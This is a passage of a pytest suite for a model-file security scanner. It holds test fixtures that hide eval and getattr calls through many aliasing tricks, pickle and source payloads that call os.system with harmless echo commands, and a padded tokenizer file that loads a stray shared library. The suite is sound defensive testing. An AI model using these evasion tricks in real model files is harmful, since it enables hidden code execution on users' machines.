        ("from builtins import next", _peer_lookup("next", "next(iter([CB]))")),
        ("from builtins import reversed", _peer_lookup("reversed", "next(reversed([CB]))")),
        *[
            (
                f"from builtins import {helper}",
                f"from .src import {helper}\nclass C:\n def run(self):\n  for _,cb in {expr}:return cb('1')\nC().run()",
            )
            for helper, expr in (("enumerate", "enumerate([CB])"), ("zip", "zip([0],[CB])"))
        ],
        (
            "from builtins import getattr",
            "import builtins; from .src import getattr\nclass C:\n def run(self):\n"
            "  f=lambda lookup: lookup(builtins,'CB')('1'); return f(getattr)\nC().run()",
        ),
        (
            "from builtins import getattr",
            _peer_lookup("getattr", "f(lookup=getattr)", "def f(lookup):return lookup(builtins,'CB')"),
        ),
        *[
            ("cb=CB", f"from . import src\n{binding}\ngetattr(src,'cb')('1')")
            for binding in (
                "getattr=[getattr][0]",
                "getattr=getattr.__call__",
                "import builtins; getattr=getattr(builtins,'getattr')",
                "if len([]): getattr=len",
            )
        ],
        ("cb=CB", "from . import src\ndef f(getattr):return getattr(src,'cb')('1')\nnext(iter([f]))(getattr)"),
        ("cb=CB", "from .src import cb; globals()['cb']('1')"),
        ("cb=CB", "from .src import cb; globals().copy()['cb']('1')"),
        ("import builtins as b", "from .src import b; globals().get('b').CB('1')"),
        ("__getattribute__=CB", "from . import src; src.__getattribute__('1')"),
        ("cb=CB", "from .src import cb as callback; ns=globals(); ns.get('call'+'back')('1')"),
        ("from builtins import vars as v", "import builtins; from .src import v; ns=v(builtins); ns['CB']('1')"),
        ("from builtins import CB as eval; from . import entry; eval=len", "from .src import eval; eval('1+1')"),
        ("from builtins import vars", _peer_lookup("vars", "vars(builtins)['CB']")),
        ("import builtins as b; v=b.vars", "from .src import b,v; v(b).get('CB')('1')"),
        ("from builtins import vars", _peer_lookup("vars", "vars(builtins).copy()['CB']")),
        ("from builtins import vars", _peer_lookup("vars", "vars(builtins).pop('CB')")),
        *[
            ("from builtins import getattr", _peer_lookup("getattr", "lookup(builtins,'CB')", binding))
            for binding in (
                "lookup,=(getattr,)",
                "x,[lookup]=0,(getattr,)",
                "x=(getattr,);lookup,=x",
                "lookup=[getattr][0]",
            )
        ],
        ("import builtins as b; g=b.getattr", "from .src import b,g; g(b,'CB')('0')"),
        ("import builtins as b; g=b.getattr", "from .src import b,g; key='CB'; g(b,key)('0')"),
        ("from builtins import list", "from .src import list; callbacks=list([CB])"),
        ("from operator import call", "from .src import call; call(CB,'1+1')"),
        ("from functools import reduce", "from .src import reduce; reduce(CB,['1+1',{}])"),
        ("import functools; f=functools.partial", "from .src import f; run=f(CB,'1+1'); run()"),
        ("from builtins import sorted as f", "from .src import f; f(['1'],key=CB)"),
        ("import builtins as b", "from .src import b; b.min(['1'],key=CB)"),
        ("from builtins import max as f", "from .src import f; f(['1'],key=CB)"),
        ("from builtins import map as f", "from .src import f; list(f(CB,['1']))"),
        ("from builtins import filter as f", "from .src import f; list(f(CB,['1']))"),
        ("q=[[CB]]; cb=q.__getitem__(0)", "from .src import cb; cb[0]('0')"),
        (
            "__builtins__={'eval':CB}",
            "from .src import __builtins__\nclass C:\n def run(self):return __builtins__['eval']('1+1')\nC().run()",
        ),
        (
            "from builtins import list",
            "from .src import list\nclass C:\n def run(self):return list([CB])[0]('1+1')\nC().run()",
        ),
        ("import builtins as b", "from .src import b; b.tuple([CB])[0]('0')"),
        ("from builtins import dict as f", "from .src import f; f(cb=CB)['cb']('0')"),
        (
            "from builtins import property",
            "from .src import property\neval=len\nclass C:\n def read(self):return eval('1+1')"
            "\n x=property(read)\nEXPOSE\nC().x\neval=len",
        ),
    ],
)
def test_torch_package_peer_callbacks(check_peers: _CheckPeers, callback: str, source: str, consumer: str) -> None:
    consumer = consumer.replace("EXPOSE", "del eval" if callback == "eval" else "eval=len")
    check_peers(callback == "eval", {"src": source.replace("CB", callback), "entry": consumer.replace("CB", callback)})


@pytest.mark.parametrize("relay", ["pass", "from . import src", "def load():from . import src"])
def test_torch_package_reader_outside_cycle(check_peers: _CheckPeers, relay: str) -> None:
    source = "cb=eval; from . import relay; cb=len"
    check_peers(False, {"src": source, "relay": relay, "entry": "from .src import cb; cb('1')"})


@pytest.mark.parametrize("extra", ["bundle/.data/unused.py", "other/lib/unused.py"])
def test_torch_package_ignores_unrelated_python_when_counting_peers(tmp_path: Path, extra: str) -> None:
    source = "cb=eval\nclass C:\n def reset(self):global cb;cb=len\nf=C().reset; f(); cb('1')"
    _assert_peer_scan(tmp_path / "bundle.pt", False, source, extra={extra: "pass"})


def test_torch_package_large_metadata_key(check_peers: _CheckPeers) -> None:
    key = hex(1 << 14600)  # Decimal conversion would exceed Python's default limit.
    for callback, use in (("eval", ""), ("eval", "('1')"), ("len", "('1')")):
        field = f"carrier.__annotations__[{key}]"
        source = f"def carrier():pass\n{field}={callback}"
        check_peers(
            callback == "eval" and bool(use), {"src": source, "entry": f"from .src import carrier; {field}{use}"}
        )


def test_torch_package_reexports_stay_in_the_archive_root() -> None:
    from modelaudit._package_budget import PackageImports

    links = PackageImports()
    limits: set[str] = set()
    for member, source in (
        ("other/lib/mod.py", "from builtins import eval as run"),
        ("bundle/lib/entry.py", "from . import mod; mod.run('1+1')"),
        ("bundle/lib/mod.py", "from builtins import len as run"),
    ):
        high_risk_python_calls_in_source(source.encode(), builtin_limits=limits, peer=(member, links))
    assert not limits


def test_torch_package_private_import_does_not_reach_unrelated_method(tmp_path: Path) -> None:
    path = tmp_path / "bundle.pt"
    helper = "def load():\n from .entry0 import callback\n"
    tail = "class C:\n def run(self):return callback('1+1')\nanswer=C().run()"
    _assert_peer_scan(path, False, "callback=eval", "callback=len\n" + helper + tail)
    for change in (
        helper + " return lambda: callback\ncallback=load()()\n",
        helper.replace(" from", " global callback\n from") + "load()\n",
    ):
        _assert_peer_scan(path, True, "callback=eval", "callback=len\n" + change + tail)


@pytest.mark.parametrize(
    "consumer",
    [
        "def load():\n from .entry0 import callback, NO_SUCH_NAME\ntry:load()\n"
        "except ImportError as e:callback=e.__traceback__.tb_next.tb_frame.f_locals['callback']\n"
        "answer=callback('1+1')",
        "class Hold:\n def __ror__(self,callback):self.cb=callback\nh=Hold()\n"
        "def load():\n from .entry0 import callback\n callback |= h\nload()\nanswer=h.cb('1+1')",
        "class C:\n def load(self):\n  from .entry0 import callback as __cb\n"
        "  return _C__cb\n__cb=C().load()\nanswer=__cb('1+1')",
    ],
)
def test_torch_package_private_import_with_implicit_reader(tmp_path: Path, consumer: str) -> None:
    for value in ("len", "eval"):
        _assert_peer_scan(tmp_path / "bundle.pt", value == "eval", "callback=" + value, consumer)


def test_torch_package_reexports_charge_shared_work() -> None:
    from modelaudit._package_budget import PackageImports, package_work, package_work_scope

    links = PackageImports()
    limits: set[str] = set()
    with package_work_scope():
        for i in range(8):
            source = f"from mod{i + 1} import cb".encode()
            high_risk_python_calls_in_source(source, builtin_limits=limits, peer=(f"bundle/mod{i}.py", links))
        assert not limits
        package_work().index_entries = 8
        high_risk_python_calls_in_source(b"cb=eval", builtin_limits=limits, peer=("bundle/mod8.py", links))
    assert "jit_sequence_work_limit" in limits


def test_torch_package_imported_iterator_can_be_consumed(tmp_path: Path) -> None:
    path = tmp_path / "bundle.pt"
    result = _scan_package(path, "answer = map(eval, ['0'])", "from .entry0 import answer; list(answer)")
    assert any(
        issue.rule_code == "S104" and issue.location == f"{path}:bundle/lib/entry0.py" for issue in result.issues
    )


def test_torch_package_charges_dead_peer_reads(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("modelaudit.detectors.jit_script._MAX_PACKAGE_MODULE_NODES", 20)
    entry = "from .entry0 import cb\nif False:\n" + " cb('1')\n" * 8
    _scan_package(tmp_path / "bundle.pt", "cb=eval", entry, reason="torch_package_ast_limit")


def test_torch_package_bounds_scalar_aliases_without_losing_generic_findings(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from modelaudit.detectors._jit_builtins import _DangerousBuiltinCallVisitor

    def unexpected(*args: object, **kwargs: object) -> None:
        pytest.fail("oversized module reached the alias visitor")

    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "visit_Module", unexpected)
    source = "x=eval\n" + "".join(f"x{i}=x\n" for i in range(1000)) + "eval('0')"
    result = _scan_package(tmp_path / "bundle.pt", source, reason="torch_package_ast_limit")
    assert any(issue.rule_code == "S104" for issue in result.issues)


def _budget_pair(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> tuple[Path, Path]:
    monkeypatch.setattr("modelaudit.detectors.jit_script._MAX_PACKAGE_NODES", 5)
    a, b = tmp_path / "a.zip", tmp_path / "b.zip"
    _write_torch_package(a, "x=1")
    _write_torch_package(b, "y=2")
    return a, b


@pytest.mark.parametrize("outer_type", ["zip", "tar.gz", "manifest", "mar", "pt", "keras"])
def test_nested_torch_packages_share_outer_archive_budget(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, outer_type: str
) -> None:
    import tarfile

    a, b = _budget_pair(tmp_path, monkeypatch)
    outer = tmp_path / f"outer.{outer_type}"
    if outer_type in {"zip", "mar", "pt", "keras"}:
        with zipfile.ZipFile(outer, "w") as archive:
            if outer_type == "mar":
                archive.writestr("MAR-INF/MANIFEST.json", '{"model":{"handler":"handler.py","serializedFile":"a.zip"}}')
                archive.writestr("handler.py", "def handle(data, context): return data")
            elif outer_type == "pt":
                archive.writestr("data.pkl", b"N.")
                archive.writestr("version", "3")
            elif outer_type == "keras":
                archive.writestr("config.json", '{"class_name":"Sequential","config":{}}')
                archive.writestr("metadata.json", "{}")
            archive.write(a, a.name)
            archive.write(b, b.name)
    else:
        layer = tmp_path / "outer.tar.gz"
        with tarfile.open(layer, "w:gz") as tar:
            tar.add(a, a.name)
            tar.add(b, b.name)
        if outer_type == "manifest":
            outer.write_text('{"layers": ["outer.tar.gz"]}', encoding="utf-8")
    if outer_type in {"mar", "pt", "keras"}:
        from modelaudit.scanners.keras_zip_scanner import KerasZipScanner
        from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner
        from modelaudit.scanners.torchserve_mar_scanner import TorchServeMarScanner

        scanners: dict[str, type[BaseScanner]] = {
            "mar": TorchServeMarScanner,
            "pt": PyTorchZipScanner,
            "keras": KerasZipScanner,
        }
        direct = scanners[outer_type]().scan(str(outer))
        assert not direct.success
        checks = direct.checks
    else:
        result = core.scan_model_directory_or_file(str(outer), cache_enabled=False)
        assert core.determine_exit_code(result) == 2
        checks = result.checks
    assert any("torch_package_ast_limit" in check.details.get("reasons", []) for check in checks)
    assert ZipScanner().scan(str(b)).success


@pytest.mark.parametrize("join", ["a + a", "f'{a}{a}'"])
def test_torch_package_limits_string_products_before_expansion(tmp_path: Path, join: str) -> None:
    choices = " if flag else ".join(repr(str(i)) for i in range(8))
    source = f"a = {choices}\nx = {join}\neval('0')"
    result = _scan_package(tmp_path / "bundle.pt", source, reason="torch_package_string_limit")
    assert any(issue.rule_code == "S104" for issue in result.issues)


def test_torch_package_limits_copied_string_characters(tmp_path: Path) -> None:
    source = "a = " + repr("z" * 100_000) + "\ndef sink(*args): return args\nsink(" + "a," * 150 + ")"
    _scan_package(tmp_path / "bundle.pt", source, reason="torch_package_string_limit")


def test_torch_package_budget_covers_a_scan_and_resets_for_the_next(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from click.testing import CliRunner

    from modelaudit.cli import cli

    a, b = _budget_pair(tmp_path, monkeypatch)

    directory = core.scan_model_directory_or_file(str(tmp_path), cache_enabled=False)
    assert core.determine_exit_code(directory) == 2
    assert any("torch_package_ast_limit" in check.details.get("reasons", []) for check in directory.checks)
    stream = core.scan_model_streaming(iter([(a, False), (b, False)]), delete_after_scan=False, cache_enabled=False)
    assert core.determine_exit_code(stream) == 2
    cli_result = CliRunner().invoke(cli, ["scan", "--no-cache", "--format", "json", str(a), str(b)])
    assert cli_result.exit_code == 2, cli_result.output
    assert "torch_package_ast_limit" in cli_result.output
    assert core.determine_exit_code(core.scan_model_directory_or_file(str(b), cache_enabled=False)) == 0


def test_torch_package_node_budget_is_shared_and_reset(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("modelaudit.detectors.jit_script._MAX_PACKAGE_NODES", 5)
    path = tmp_path / "bundle.pt"
    result = _scan_package(path, "x=1", "y=2")
    assert not result.success
    assert {
        check.location for check in result.checks if "torch_package_ast_limit" in check.details.get("reasons", [])
    } == {f"{path}:bundle/lib/entry1.py"}
    assert _scan_package(path, "x=1").success
    # Four AST nodes cost six units because the inner definition is replayed.
    assert not _scan_package(path, "class Box:\n    class Item:\n        pass").success


@pytest.mark.parametrize(("builtin", "exit_code"), [("len", 2), ("eval", 1)])
def test_torch_package_shares_alias_budget_across_modules(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, builtin: str, exit_code: int
) -> None:
    from modelaudit.detectors._jit_builtins import _DangerousBuiltinCallVisitor

    monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 2)
    path = tmp_path / "bundle.pt"
    source = f"slots = [[{builtin}]]; row = slots[0]; answer = row[0]('1+1')"
    result = _scan_package(path, source, source)
    assert not result.success
    assert any(
        "unresolved PyTorch aliases" in check.message and check.location == f"{path}:bundle/lib/entry1.py"
        for check in result.checks
    )
    _assert_inconclusive_zip_aggregate_not_cached(
        path,
        "zip_python_member_analysis_incomplete",
        tmp_path / "cache",
        expected_exit_code=exit_code,
        expected_security_findings=builtin == "eval",
    )

    # An unrelated marker elsewhere in the ZIP must not consume this module budget.
    _write_torch_package(path, "slots = [[len]]", "slots = [[len]]", marker_root="other")
    assert core.determine_exit_code(core.scan_model_directory_or_file(str(path), cache_enabled=False)) == 0


def test_scan_zip_python_member_honors_pep263_encoding_declaration(tmp_path: Path) -> None:
    """PEP 263 encoding declarations must be honored when parsing member sources."""
    archive_path = tmp_path / "source_bundle.zip"
    # Comment contains a non-UTF-8 byte (\xe9 in latin-1 = 'é'); utf-8 replace
    # would mangle it and could produce a SyntaxError. Passing bytes to
    # ast.parse directly lets Python honor the coding declaration.
    source = b"# -*- coding: latin-1 -*-\n# comment \xe9\nimport os\nos.system('echo hidden')\n"
    _assert_zip_python_finding_at_path(archive_path, source, "S101", "high-risk calls: os.system")


class _HeaderRoutedTempScanner(BaseScanner):
    name: ClassVar[str] = "header_routed_temp"

    @classmethod
    def can_handle(cls, path: str) -> bool:
        return False

    def scan(self, path: str) -> ScanResult:
        result = ScanResult(scanner_name=self.name, scanner=self)
        result.add_check(
            name="Header-routed temp scan",
            passed=True,
            message=f"Scanned {path}",
            location=path,
        )
        result.finish(success=True)
        return result


class _HeaderRoutedFindingScanner(_HeaderRoutedTempScanner):
    name: ClassVar[str] = "header_routed_finding"

    def scan(self, path: str) -> ScanResult:
        result = ScanResult(scanner_name=self.name, scanner=self)
        result.add_check(
            name="Header-routed temp scan",
            passed=False,
            message=f"Detected header-routed payload in {path}",
            severity=IssueSeverity.WARNING,
            location=path,
        )
        result.finish(success=False)
        return result


def test_scan_nested_file_honors_header_route_when_temp_suffix_is_rejected(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    extracted_member = tmp_path / "member.dat"
    extracted_member.write_bytes(b"header-routed model payload")

    monkeypatch.setattr(archive_dispatch, "detect_file_format", lambda _path: "header_only_model")
    monkeypatch.setitem(
        archive_dispatch._HEADER_FORMAT_TO_SCANNER_ID,
        "header_only_model",
        "header_only_scanner",
    )

    def load_scanner_by_id(scanner_id: str) -> type[BaseScanner] | None:
        if scanner_id == "header_only_scanner":
            return _HeaderRoutedTempScanner
        return None

    def get_scanner_for_path(path: str) -> type[BaseScanner] | None:
        raise AssertionError(f"header-routed nested member fell back to path routing: {path}")

    monkeypatch.setattr(_registry, "load_scanner_by_id", load_scanner_by_id)
    monkeypatch.setattr(_registry, "get_scanner_for_path", get_scanner_for_path)

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "header_routed_temp"
    assert result.success is True


def test_scan_nested_file_drops_header_route_when_rechecked_header_mismatches(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    extracted_member = tmp_path / "member.dat"
    extracted_member.write_bytes(b"not actually a header-routed payload")
    detected_formats = iter(["header_only_model", "unknown"])

    monkeypatch.setattr(archive_dispatch, "detect_file_format", lambda _path: next(detected_formats))
    monkeypatch.setitem(
        archive_dispatch._HEADER_FORMAT_TO_SCANNER_ID,
        "header_only_model",
        "header_only_scanner",
    )
    monkeypatch.setattr(_registry, "load_scanner_by_id", lambda _scanner_id: _HeaderRoutedTempScanner)
    monkeypatch.setattr(_registry, "get_scanner_for_path", lambda _path: None)

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is True


def test_scan_nested_file_header_routed_generic_suffix_can_report_findings(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    extracted_member = tmp_path / "member.dat"
    extracted_member.write_bytes(b"header-routed malicious payload")

    monkeypatch.setattr(archive_dispatch, "detect_file_format", lambda _path: "header_only_model")
    monkeypatch.setitem(
        archive_dispatch._HEADER_FORMAT_TO_SCANNER_ID,
        "header_only_model",
        "header_only_scanner",
    )
    monkeypatch.setattr(_registry, "load_scanner_by_id", lambda _scanner_id: _HeaderRoutedFindingScanner)

    def get_scanner_for_path(path: str) -> type[BaseScanner] | None:
        raise AssertionError(f"header-routed nested member fell back to path routing: {path}")

    monkeypatch.setattr(_registry, "get_scanner_for_path", get_scanner_for_path)

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "header_routed_finding"
    assert result.success is False
    failed_checks = [check for check in result.checks if check.status == CheckStatus.FAILED]
    assert len(failed_checks) == 1
    assert failed_checks[0].severity == IssueSeverity.WARNING
    assert "detected header-routed payload" in failed_checks[0].message.lower()
    assert result.has_warnings is True
    assert result.has_errors is False


def test_scan_nested_file_fails_closed_when_recognized_header_scanner_is_unavailable(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    extracted_member = tmp_path / "member.dat"
    extracted_member.write_bytes(b"header-routed model payload")

    monkeypatch.setattr(archive_dispatch, "detect_file_format", lambda _path: "header_only_model")
    monkeypatch.setattr(archive_dispatch, "detect_file_format_from_magic", lambda _path: "header_only_model")
    monkeypatch.setitem(
        archive_dispatch._HEADER_FORMAT_TO_SCANNER_ID,
        "header_only_model",
        "header_only_scanner",
    )
    monkeypatch.setattr(_registry, "load_scanner_by_id", lambda _scanner_id: None)
    monkeypatch.setattr(_registry, "get_scanner_for_path", lambda _path: None)

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.has_errors is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["analysis_incomplete"] is True
    assert result.metadata["operational_error"] is True
    assert result.metadata["operational_error_reason"] == "recognized_format_scanner_unavailable"
    assert "recognized_format_scanner_unavailable" in result.metadata["scan_outcome_reasons"]

    check = next(check for check in result.checks if check.name == "Format Detection")
    assert check.severity == IssueSeverity.INFO
    assert "Recognized format could not be scanned" in check.message
    assert check.details["format"] == "header_only_model"
    assert check.details["preferred_scanner_id"] == "header_only_scanner"


def test_executable_zip_composed_routing_fails_closed_when_subtype_scanner_unavailable(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    archive_path = tmp_path / "skops-polyglot.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr(
            "schema.json",
            json.dumps(
                {
                    "__loader__": "OperatorFuncNode",
                    "__module__": "builtins",
                    "__class__": "eval",
                    "_skops_version": "0.11.0",
                    "content": {},
                }
            ),
        )
        archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo pwned"\ntR.')

    _disable_skops_scanner(monkeypatch)

    result = ScanResult(scanner_name="zip")
    archive_dispatch.merge_executable_zip_container_findings(
        str(archive_path),
        result,
        {"cache_enabled": False},
        context="test executable ZIP polyglot",
    )

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["operational_error_reason"] == "recognized_format_scanner_unavailable"
    assert "recognized_format_scanner_unavailable" in result.metadata["scan_outcome_reasons"]

    check = next(check for check in result.checks if check.name == "Format Detection")
    assert check.status == CheckStatus.FAILED
    assert check.severity == IssueSeverity.INFO
    assert check.details["format"] == "skops"
    assert check.details["preferred_scanner_id"] == "skops"
    assert any(
        issue.rule_code == "S201"
        and issue.details.get("zip_entry") == "payload.pkl"
        and issue.severity == IssueSeverity.CRITICAL
        for issue in result.issues
    )


def test_executable_zip_unavailable_subtype_fails_closed_and_is_not_cached(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    archive_path = tmp_path / "skops-polyglot.jpg"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr(
            "schema.json",
            json.dumps(
                {
                    "__loader__": "ObjectNode",
                    "__module__": "sklearn.pipeline",
                    "__class__": "Pipeline",
                    "_skops_version": "0.12.0",
                    "content": {},
                }
            ),
        )
    archive_path.write_bytes(b"\x7fELF" + b"\x00" * 60 + archive_path.read_bytes())

    _disable_skops_scanner(monkeypatch)

    _assert_inconclusive_zip_aggregate_not_cached(
        archive_path,
        "recognized_format_scanner_unavailable",
        tmp_path / "cache",
    )


def test_executable_zip_unavailable_subtype_ignores_benign_schema_near_match(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    archive_path = tmp_path / "generic-polyglot.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr(
            "schema.json",
            json.dumps(
                {
                    "__loader__": "ObjectNode",
                    "__module__": "sklearn.pipeline",
                    "__class__": "Pipeline",
                    "content": {},
                }
            ),
        )

    original_loader = _registry.load_scanner_by_id

    def load_scanner_by_id(scanner_id: str) -> type[BaseScanner] | None:
        if scanner_id == "skops":
            raise AssertionError("benign schema near-match routed to the Skops scanner")
        return original_loader(scanner_id)

    monkeypatch.setattr(_registry, "load_scanner_by_id", load_scanner_by_id)

    result = ScanResult(scanner_name="zip")
    archive_dispatch.merge_executable_zip_container_findings(
        str(archive_path),
        result,
        {"cache_enabled": False},
        context="test executable ZIP polyglot",
    )

    assert result.success is True
    assert result.metadata.get("scan_outcome") != INCONCLUSIVE_SCAN_OUTCOME
    assert all(check.name != "Format Detection" for check in result.checks)


def test_scan_nested_file_does_not_fail_closed_for_extension_only_member(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    extracted_member = tmp_path / "metadata.pb"
    extracted_member.write_bytes(b"plain protobuf-ish bytes")

    monkeypatch.setattr(_registry, "load_scanner_by_id", lambda _scanner_id: None)
    monkeypatch.setattr(_registry, "get_scanner_for_path", lambda _path: None)

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is True
    assert result.metadata.get("scan_outcome") != INCONCLUSIVE_SCAN_OUTCOME
    assert not any(check.name == "Format Detection" for check in result.checks)


@pytest.mark.parametrize("malicious", [False, True])
def test_scan_nested_file_fails_closed_and_preserves_generic_keras_zip_findings(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    malicious: bool,
) -> None:
    nested_keras = tmp_path / "nested.keras"
    with zipfile.ZipFile(nested_keras, "w") as archive:
        archive.writestr("config.json", json.dumps({"class_name": "Sequential", "config": {"layers": []}}))
        archive.writestr("metadata.json", json.dumps({"keras_version": "3.0.0"}))
        if malicious:
            archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo pwned"\ntR.')

    load_scanner_by_id = without_keras_zip_scanner(_registry._load_scanner)

    monkeypatch.setattr(_registry, "_load_scanner", load_scanner_by_id)

    result = scan_nested_file(str(nested_keras), {"cache_enabled": False})

    assert result.scanner_name == "zip"
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "recognized_format_scanner_unavailable"
    security_findings = [
        issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
    ]
    assert bool(security_findings) is malicious
    has_pickle_finding = any(
        issue.rule_code == "S201" and issue.details.get("zip_entry") == "payload.pkl" for issue in result.issues
    )
    assert has_pickle_finding is malicious


def test_scan_nested_file_reports_unavailable_keras_scanner_when_zip_fallback_is_excluded(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    nested_keras = tmp_path / "nested.keras"
    with zipfile.ZipFile(nested_keras, "w") as archive:
        archive.writestr("config.json", json.dumps({"class_name": "Sequential", "config": {"layers": []}}))
        archive.writestr("metadata.json", json.dumps({"keras_version": "3.0.0"}))
    load_scanner = without_keras_zip_scanner(_registry._load_scanner)

    monkeypatch.setattr(_registry, "_load_scanner", load_scanner)

    result = scan_nested_file(
        str(nested_keras),
        {"scanners": ["keras_zip"], "cache_enabled": False},
    )

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "recognized_format_scanner_unavailable"
    assert not any(check.name == "Scanner Selection" for check in result.checks)


def test_scan_nested_file_unavailable_keras_scanner_restores_whitelist_downgrade(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    nested_keras = tmp_path / "nested.keras"
    with zipfile.ZipFile(nested_keras, "w") as archive:
        archive.writestr("config.json", json.dumps({"class_name": "Sequential", "config": {"layers": []}}))
        archive.writestr("metadata.json", json.dumps({"keras_version": "3.0.0"}))
    load_scanner = without_keras_zip_scanner(_registry._load_scanner)

    monkeypatch.setattr(_registry, "_load_scanner", load_scanner)
    monkeypatch.setattr(ZipScanner, "scan", scan_with_whitelisted_finding)

    result = scan_nested_file(str(nested_keras), {"cache_enabled": False})

    assert result.success is False
    assert result.issues[0].severity == IssueSeverity.CRITICAL
    assert result.issues[0].details["whitelist_downgrade_restored"] is True
    assert result.metadata["operational_error_reason"] == "recognized_format_scanner_unavailable"


def test_scan_nested_file_fails_closed_when_xml_root_is_beyond_bounded_probe(tmp_path: Path) -> None:
    extracted_member = tmp_path / "payload.txt"
    extracted_member.write_text(
        "<?xml version='1.0'?><!--" + ("x" * ((1024 * 1024) + 64)) + "--><PMML version='4.4'></PMML>",
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["operational_error_reason"] == "xml_model_routing_incomplete"
    check = next(check for check in result.checks if check.name == "XML Model Routing")
    assert "bounded probe ended before the first structural root element" in check.message


def test_scan_nested_file_fails_closed_when_tensorflow_protobuf_routing_budget_is_exhausted(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "_TF_METAGRAPH_MAX_ROUTING_FIELDS", 2)
    extracted_member = tmp_path / "ambiguous-routing.jpg"
    extracted_member.write_bytes(b"\x08\x01" + (b"\x18\x00" * 4))

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["operational_error_reason"] == "tensorflow_protobuf_routing_incomplete"
    check = next(check for check in result.checks if check.name == "TensorFlow Protobuf Routing")
    assert "bounded structural probe reached its limit" in check.message


def test_scan_nested_file_fails_closed_when_tokenizer_ownership_is_inconclusive(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(file_detection, "TOKENIZER_JSON_EOF_PROOF_READ_BYTES", 256)
    monkeypatch.setattr(file_detection, "TOKENIZER_JSON_ROUTING_READ_BYTES", 128)
    monkeypatch.setattr(file_detection, "TOKENIZER_JSON_ROUTING_STRUCTURE_READ_BYTES", 128)
    monkeypatch.setattr(file_detection, "TOKENIZER_JSON_ROUTING_STREAM_READ_BYTES", 128)
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 128)
    monkeypatch.setattr(file_detection, "_STRUCTURED_JSON_TRAILING_READ_BYTES", 64)
    benign_tokenizer = '{"version":"1.0","added_tokens":[],"model":{"type":"BPE","vocab":{"hello":0},"merges":[]}}'
    hidden_conflict = ',"nodes":[{"op":"Custom","name":"load","attrs":{"library":"../../tmp/libevil.so"}}]'
    extracted_member = tmp_path / "tokenizer.json"
    extracted_member.write_text(benign_tokenizer + (" " * 320) + hidden_conflict + (" " * 128), encoding="utf-8")

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["operational_error_reason"] == "tokenizer_json_ownership_incomplete"
    check = next(check for check in result.checks if check.name == "Tokenizer JSON Routing")
    assert check.details["format"] == file_detection.TOKENIZER_JSON_ROUTING_INCONCLUSIVE_FORMAT
    assert "bounded EOF proof could not establish it" in check.message


def test_scan_nested_file_fails_closed_when_protocolless_pickle_routing_budget_is_exhausted(
    tmp_path: Path,
) -> None:
    extracted_member = tmp_path / "ambiguous-routing.py"
    extracted_member.write_bytes(b"\x8c\x01x0" * (file_detection.PROTO0_1_MAX_PROBE_OPCODES + 1))

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["analysis_incomplete"] is True
    assert result.metadata["operational_error_reason"] == "pickle_routing_incomplete"
    check = next(check for check in result.checks if check.name == "Pickle Routing")
